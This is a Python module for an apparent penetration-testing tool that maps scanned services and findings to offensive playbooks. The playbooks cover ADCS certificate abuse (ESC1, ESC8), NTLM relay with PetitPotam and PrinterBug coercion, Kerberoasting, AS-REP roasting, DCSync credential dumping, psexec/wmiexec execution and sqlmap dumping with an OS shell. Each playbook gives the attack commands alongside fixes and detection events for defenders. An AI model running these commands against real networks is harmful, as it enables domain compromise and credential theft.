"""
Gideão Alto Test — AI Offensive Engine
Rule-based offensive guidance: exploitation playbooks, purple team analysis,
and next-step suggestions. No external API calls.
"""
from __future__ import annotations


ADCS_PLAYBOOKS = {
    "ESC1": {
        "name": "ADCS ESC1 — EnrolleeSuppliesSubject",
        "description": "Certificate template allows requester to specify a SAN, enabling impersonation of any user including Domain Admin.",
        "mitre": "T1649",
        "steps": [
            {"phase": "reconnaissance", "command": "certipy find -u '<user>@<domain>' -p '<pass>' -dc-ip <dc_ip> -vulnerable", "description": "Enumerate vulnerable certificate templates"},
            {"phase": "exploitation", "command": "certipy req -u '<user>@<domain>' -p '<pass>' -ca '<ca_name>' -template '<template>' -upn 'administrator@<domain>' -dc-ip <dc_ip>", "description": "Request certificate with admin SAN"},
            {"phase": "exploitation", "command": "certipy auth -pfx administrator.pfx -dc-ip <dc_ip>", "description": "Authenticate with forged certificate to obtain NT hash"},
            {"phase": "post-exploitation", "command": "impacket-secretsdump -hashes :<nt_hash> '<domain>/administrator@<dc_ip>'", "description": "DCSync to dump all domain credentials"},
        ],
        "impact": "Full domain compromise via certificate abuse",
        "purple_team": {
            "correction": "Remove 'EnrolleeSuppliesSubject' flag from certificate template. Require CA manager approval.",
            "mitigation": "Enable Certificate-Based Authentication audit events. Restrict enrollment permissions to specific groups.",
            "detection": "Monitor Event ID 4886/4887 (certificate requests). Alert on SAN mismatch between requester and certificate subject.",
        },
    },
    "ESC8": {
        "name": "ADCS ESC8 — HTTP Web Enrollment without EPA",
        "description": "AD CS Web Enrollment endpoint without Extended Protection for Authentication enables NTLM relay.",
        "mitre": "T1557.001",
        "steps": [
            {"phase": "reconnaissance", "command": "nxc ldap <dc_ip> -u '<user>' -p '<pass>' -M adcs", "description": "Find CA with HTTP enrollment enabled"},
            {"phase": "exploitation", "command": "impacket-ntlmrelayx -t http://<ca_ip>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController", "description": "Start NTLM relay targeting ADCS web enrollment"},
            {"phase": "exploitation", "command": "python3 PetitPotam.py <attacker_ip> <dc_ip>", "description": "Coerce DC authentication via MS-EFSRPC"},
            {"phase": "exploitation", "command": "certipy auth -pfx <dc_cert>.pfx -dc-ip <dc_ip>", "description": "Authenticate with relayed DC certificate"},
            {"phase": "post-exploitation", "command": "impacket-secretsdump -hashes :<nt_hash> '<domain>/<dc_hostname>$@<dc_ip>'", "description": "DCSync with DC machine account"},
        ],
        "impact": "Full domain compromise via NTLM relay to ADCS",
        "purple_team": {
            "correction": "Enable EPA (Extended Protection for Authentication) on IIS ADCS site. Disable HTTP enrollment, enforce HTTPS only.",
            "mitigation": "Disable NTLM on the CA server. Apply KB5005413. Enable LDAP signing and channel binding.",
            "detection": "Monitor for PetitPotam coercion (Event ID 5145 on EFSRPC named pipe). Alert on certificate requests from machine accounts via HTTP.",
        },
    },
}

NTLM_PLAYBOOKS = {
    "petitpotam": {
        "name": "PetitPotam — NTLM Coercion via MS-EFSRPC",
        "mitre": "T1187",
        "steps": [
            {"phase": "reconnaissance", "command": "nxc smb <target_ip> -u '' -p '' --gen-relay-list relay_targets.txt", "description": "Identify hosts without SMB signing"},
            {"phase": "exploitation", "command": "impacket-ntlmrelayx -tf relay_targets.txt -smb2support -socks", "description": "Start NTLM relay with SOCKS proxy"},
            {"phase": "exploitation", "command": "python3 PetitPotam.py <attacker_ip> <target_ip>", "description": "Trigger NTLM authentication coercion"},
            {"phase": "post-exploitation", "command": "proxychains impacket-secretsdump '<domain>/<user>@<target_ip>' -no-pass", "description": "Dump credentials via relayed session"},
        ],
        "impact": "Credential theft and lateral movement via NTLM relay",
        "purple_team": {
            "correction": "Apply KB5005413 to block unauthenticated EFS RPC calls. Enable SMB signing on all hosts.",
            "mitigation": "Disable NTLM where possible. Enable LDAP signing and channel binding on all DCs.",
            "detection": "Monitor for EFS RPC calls to named pipe (lsarpc). Alert on NTLM relay patterns in authentication logs.",
        },
    },
    "printerbug": {
        "name": "PrinterBug — MS-RPRN Coercion",
        "mitre": "T1187",
        "steps": [
            {"phase": "reconnaissance", "command": "rpcdump.py <target_ip> | grep MS-RPRN", "description": "Check if Print Spooler is exposed"},
            {"phase": "exploitation", "command": "python3 printerbug.py '<domain>/<user>:<pass>'@<target_ip> <attacker_ip>", "description": "Coerce authentication via Print Spooler"},
        ],
        "impact": "NTLM coercion for relay attacks",
        "purple_team": {
            "correction": "Disable Print Spooler service on servers (especially DCs) that do not need printing.",
            "mitigation": "Block inbound SMB on servers from non-admin subnets.",
            "detection": "Monitor for unusual Print Spooler RPC connections between servers.",
        },
    },
}

KERBEROS_PLAYBOOKS = {
    "kerberoasting": {
        "name": "Kerberoasting",
        "mitre": "T1558.003",
        "steps": [
            {"phase": "reconnaissance", "command": "impacket-GetUserSPNs '<domain>/<user>:<pass>' -dc-ip <dc_ip> -request -outputfile kerberoast.txt", "description": "Request TGS tickets for service accounts"},
            {"phase": "exploitation", "command": "hashcat -m 13100 kerberoast.txt <wordlist> --force", "description": "Crack service account passwords offline"},
            {"phase": "post-exploitation", "command": "nxc smb <target_ip> -u '<svc_account>' -p '<cracked_pass>' --shares", "description": "Use cracked credentials for lateral movement"},
        ],
        "impact": "Service account compromise, potential privilege escalation",
        "purple_team": {
            "correction": "Use gMSA (Group Managed Service Accounts) with 120+ character random passwords. Remove SPNs from unused accounts.",
            "mitigation": "Enforce AES256 encryption for Kerberos tickets. Set 25+ character passwords for service accounts.",
            "detection": "Monitor Event ID 4769 (TGS requests) for encryption type RC4 (0x17). Alert on bulk TGS requests.",
        },
    },
    "asreproasting": {
        "name": "AS-REP Roasting",
        "mitre": "T1558.004",
        "steps": [
            {"phase": "reconnaissance", "command": "impacket-GetNPUsers '<domain>/' -dc-ip <dc_ip> -usersfile users.txt -no-pass -outputfile asrep.txt", "description": "Find accounts with DONT_REQUIRE_PREAUTH"},
            {"phase": "exploitation", "command": "hashcat -m 18200 asrep.txt <wordlist> --force", "description": "Crack AS-REP hashes offline"},
        ],
        "impact": "Account compromise without prior credentials",
        "purple_team": {
            "correction": "Remove 'Do not require Kerberos preauthentication' flag from all accounts.",
            "mitigation": "Enforce strong password policy (15+ characters). Audit accounts with this flag quarterly.",
            "detection": "Monitor Event ID 4768 with pre-authentication type 0. Alert on requests from unusual IPs.",
        },
    },
}

LATERAL_MOVEMENT_PLAYBOOKS = {
    "psexec": {
        "name": "PsExec via Impacket",
        "mitre": "T1569.002",
        "steps": [
            {"phase": "exploitation", "command": "impacket-psexec '<domain>/<user>:<pass>'@<target_ip>", "description": "Remote code execution via SMB service creation"},
        ],
    },
    "wmiexec": {
        "name": "WMI Execution",
        "mitre": "T1047",
        "steps": [
            {"phase": "exploitation", "command": "impacket-wmiexec '<domain>/<user>:<pass>'@<target_ip>", "description": "Remote code execution via WMI"},
        ],
    },
    "dcsync": {
        "name": "DCSync",
        "mitre": "T1003.006",
        "steps": [
            {"phase": "post-exploitation", "command": "impacket-secretsdump '<domain>/<user>:<pass>'@<dc_ip> -just-dc", "description": "Replicate all domain credentials via DRSUAPI"},
        ],
        "impact": "Full credential dump of the domain",
        "purple_team": {
            "correction": "Restrict Replicating Directory Changes permissions to Domain Controllers only.",
            "mitigation": "Implement tiered administration. Place DCs in isolated Tier 0 OU.",
            "detection": "Monitor Event ID 4662 for DRSUAPI replication requests from non-DC sources.",
        },
    },
}

WEB_PLAYBOOKS = {
    "sqli": {
        "name": "SQL Injection",
        "mitre": "T1190",
        "steps": [
            {"phase": "reconnaissance", "command": "sqlmap -u '<url>?param=test' --dbs --batch", "description": "Enumerate databases via SQLi"},
            {"phase": "exploitation", "command": "sqlmap -u '<url>?param=test' -D <db> --tables --dump --batch", "description": "Dump database contents"},
            {"phase": "exploitation", "command": "sqlmap -u '<url>?param=test' --os-shell --batch", "description": "Attempt OS command execution via SQLi"},
        ],
        "impact": "Data exfiltration, potential RCE",
        "purple_team": {
            "correction": "Use parameterized queries/prepared statements. Implement ORM.",
            "mitigation": "WAF with SQL injection rules. Least-privilege DB user (no FILE, no SUPER).",
            "detection": "Monitor for SQLi patterns in WAF/IDS logs. Alert on unusual DB queries.",
        },
    },
    "exposed_service": {
        "name": "Exposed Management Interface",
        "mitre": "T1133",
        "steps": [
            {"phase": "reconnaissance", "command": "nmap -sV -sC -p <port> <target_ip>", "description": "Fingerprint exposed service"},
            {"phase": "exploitation", "command": "nxc <protocol> <target_ip> -u admin -p admin", "description": "Test default credentials"},
        ],
        "impact": "Unauthorized access to management interfaces",
        "purple_team": {
            "correction": "Restrict management interfaces to management VLAN. Require VPN or jumpbox.",
            "mitigation": "Change default credentials. Enable MFA. Implement IP allowlisting.",
            "detection": "Monitor for login attempts on management ports from non-management subnets.",
        },
    },
}

PLAYBOOKS = {
    "adcs": ADCS_PLAYBOOKS,
    "ntlm": NTLM_PLAYBOOKS,
    "kerberos": KERBEROS_PLAYBOOKS,
    "lateral_movement": LATERAL_MOVEMENT_PLAYBOOKS,
    "web": WEB_PLAYBOOKS,
}

SERVICE_RISK_MAP = {
    "mysql": {"playbooks": ["sqli", "exposed_service"], "risk": "high", "note": "Database exposed — check authentication bypass, default credentials, UDF injection"},
    "mssql": {"playbooks": ["sqli", "exposed_service"], "risk": "high", "note": "MSSQL exposed — check xp_cmdshell, linked servers, stacked queries"},
    "rdp": {"playbooks": ["exposed_service"], "risk": "medium", "note": "RDP exposed — check BlueKeep (CVE-2019-0708), NLA bypass, brute force"},
    "smb": {"playbooks": ["petitpotam", "exposed_service"], "risk": "medium", "note": "SMB exposed — check signing, EternalBlue (MS17-010), null sessions"},
    "ldap": {"playbooks": ["kerberoasting", "asreproasting"], "risk": "high", "note": "LDAP exposed — check anonymous bind, password in description field"},
    "ssh": {"playbooks": ["exposed_service"], "risk": "low", "note": "SSH service — check weak ciphers, key-based auth enforcement, known CVEs"},
    "http": {"playbooks": ["sqli", "exposed_service"], "risk": "medium", "note": "HTTP service — check for web vulnerabilities, directory listing, exposed panels"},
    "https": {"playbooks": ["sqli", "exposed_service"], "risk": "medium", "note": "HTTPS — check TLS configuration, certificate issues, web vulnerabilities"},
    "vnc": {"playbooks": ["exposed_service"], "risk": "high", "note": "VNC exposed — check authentication bypass, weak passwords, no encryption"},
    "kerberos": {"playbooks": ["kerberoasting", "asreproasting"], "risk": "medium", "note": "Kerberos — check for AS-REP roasting, kerberoasting targets"},
    "msrpc": {"playbooks": ["petitpotam", "printerbug"], "risk": "medium", "note": "RPC exposed — check for coercion attacks (PetitPotam, PrinterBug)"},
}


def suggest_next_steps(findings: list[dict], services: list[dict]) -> list[dict]:
    suggestions = []
    seen_services = {}
    for svc in services:
        key = svc.get("service_name", "").lower()
        host = svc.get("host", "")
        port = svc.get("port", 0)
        if key in SERVICE_RISK_MAP:
            info = SERVICE_RISK_MAP[key]
            if key not in seen_services:
                seen_services[key] = []
            seen_services[key].append(f"{host}:{port}")
            for pb_key in info["playbooks"]:
                all_pbs = {**ADCS_PLAYBOOKS, **NTLM_PLAYBOOKS, **KERBEROS_PLAYBOOKS,
                           **LATERAL_MOVEMENT_PLAYBOOKS, **WEB_PLAYBOOKS}
                if pb_key in all_pbs:
                    pb = all_pbs[pb_key]
                    suggestions.append({
                        "priority": info["risk"],
                        "service": key,
                        "targets": [f"{host}:{port}"],
                        "playbook": pb["name"],
                        "mitre": pb.get("mitre", ""),
                        "first_step": pb["steps"][0]["command"] if pb["steps"] else "",
                        "note": info["note"],
                    })

    sev_order = {"critical": 0, "high": 1, "medium": 2, "low": 3}
    finding_titles = set()
    for f in findings:
        title = f.get("title", "")
        if title in finding_titles:
            continue
        finding_titles.add(title)
        sev = f.get("severity", "info")
        target = f.get("target", "")
        if sev in ("critical", "high"):
            suggestions.append({
                "priority": sev,
                "type": "exploit_finding",
                "finding": title,
                "target": target,
                "recommendation": f"Investigate and exploit: {title} on {target}",
            })

    priority_order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
    suggestions.sort(key=lambda s: priority_order.get(s.get("priority", "info"), 5))
    seen = set()
    deduped = []
    for s in suggestions:
        key = (s.get("playbook", ""), s.get("finding", ""), s.get("service", ""))
        if key not in seen:
            seen.add(key)
            deduped.append(s)
    return deduped


def generate_purple_team(finding: dict) -> dict:
    title_lower = (finding.get("title", "") + " " + finding.get("description", "")).lower()
    if "adcs" in title_lower or "certificate" in title_lower or "esc1" in title_lower:
        pb = ADCS_PLAYBOOKS.get("ESC1", ADCS_PLAYBOOKS.get("ESC8", {}))
        return pb.get("purple_team", _generic_purple_team(finding))
    if "ntlm" in title_lower or "relay" in title_lower or "petitpotam" in title_lower:
        return NTLM_PLAYBOOKS["petitpotam"].get("purple_team", _generic_purple_team(finding))
    if "kerberoast" in title_lower or "spn" in title_lower:
        return KERBEROS_PLAYBOOKS["kerberoasting"].get("purple_team", _generic_purple_team(finding))
    if "asrep" in title_lower or "preauth" in title_lower:
        return KERBEROS_PLAYBOOKS["asreproasting"].get("purple_team", _generic_purple_team(finding))
    if "dcsync" in title_lower or "replicat" in title_lower:
        return LATERAL_MOVEMENT_PLAYBOOKS["dcsync"].get("purple_team", _generic_purple_team(finding))
    if "sql" in title_lower and "inject" in title_lower:
        return WEB_PLAYBOOKS["sqli"].get("purple_team", _generic_purple_team(finding))
    if "vnc" in title_lower or "rdp" in title_lower or "exposed" in title_lower:
        return WEB_PLAYBOOKS["exposed_service"].get("purple_team", _generic_purple_team(finding))
    if "smb" in title_lower and "sign" in title_lower:
        return NTLM_PLAYBOOKS["petitpotam"].get("purple_team", _generic_purple_team(finding))
    return _generic_purple_team(finding)


def _generic_purple_team(finding: dict) -> dict:
    sev = finding.get("severity", "medium")
    rec = finding.get("recommendation", "")
    return {
        "correction": rec if rec else f"Address the {sev}-severity finding. Apply vendor patches and harden configuration.",
        "mitigation": "Implement defense-in-depth: network segmentation, least privilege, monitoring.",
        "detection": f"Create detection rule for exploitation attempts. Monitor logs for indicators related to this finding.",
    }


def build_exploitation_playbook(finding: dict, services: list[dict]) -> dict:
    title_lower = (finding.get("title", "") + " " + finding.get("description", "")).lower()
    all_playbooks = {
        **{k: v for k, v in ADCS_PLAYBOOKS.items()},
        **{k: v for k, v in NTLM_PLAYBOOKS.items()},
        **{k: v for k, v in KERBEROS_PLAYBOOKS.items()},
        **{k: v for k, v in LATERAL_MOVEMENT_PLAYBOOKS.items()},
        **{k: v for k, v in WEB_PLAYBOOKS.items()},
    }
    matched = []
    keywords_map = {
        "ESC1": ["esc1", "enrolleesuppliessubject", "adcs", "certificate template"],
        "ESC8": ["esc8", "web enrollment", "http enrollment", "adcs http"],
        "petitpotam": ["petitpotam", "efsrpc", "ntlm coercion", "ntlm relay"],
        "printerbug": ["printerbug", "printer", "ms-rprn", "spooler"],
        "kerberoasting": ["kerberoast", "spn", "service ticket"],
        "asreproasting": ["asrep", "preauth", "as-rep"],
        "psexec": ["psexec", "smb exec"],
        "wmiexec": ["wmiexec", "wmi exec"],
        "dcsync": ["dcsync", "dc sync", "drsuapi", "replicat"],
        "sqli": ["sql inject", "sqli", "database inject"],
        "exposed_service": ["exposed", "default cred", "management interface"],
    }
    for key, keywords in keywords_map.items():
        for kw in keywords:
            if kw in title_lower:
                if key in all_playbooks:
                    matched.append(all_playbooks[key])
                break

    for svc in services:
        svc_name = svc.get("service_name", "").lower()
        if svc_name in SERVICE_RISK_MAP:
            info = SERVICE_RISK_MAP[svc_name]
            for pb_key in info["playbooks"]:
                if pb_key in all_playbooks:
                    pb = all_playbooks[pb_key]
                    if pb not in matched:
                        matched.append(pb)

    if not matched:
        matched.append({
            "name": "Generic Exploitation",
            "steps": [
                {"phase": "reconnaissance", "command": f"nmap -sV -sC -p- {finding.get('target', '<target>')}", "description": "Full port scan with version detection"},
                {"phase": "exploitation", "command": "# Manual analysis required based on service versions", "description": "Research CVEs for identified service versions"},
            ],
            "impact": "Depends on identified vulnerabilities",
        })

    return {
        "finding": finding.get("title", ""),
        "target": finding.get("target", ""),
        "severity": finding.get("severity", ""),
        "playbooks": matched,
        "total_steps": sum(len(p.get("steps", [])) for p in matched),
    }
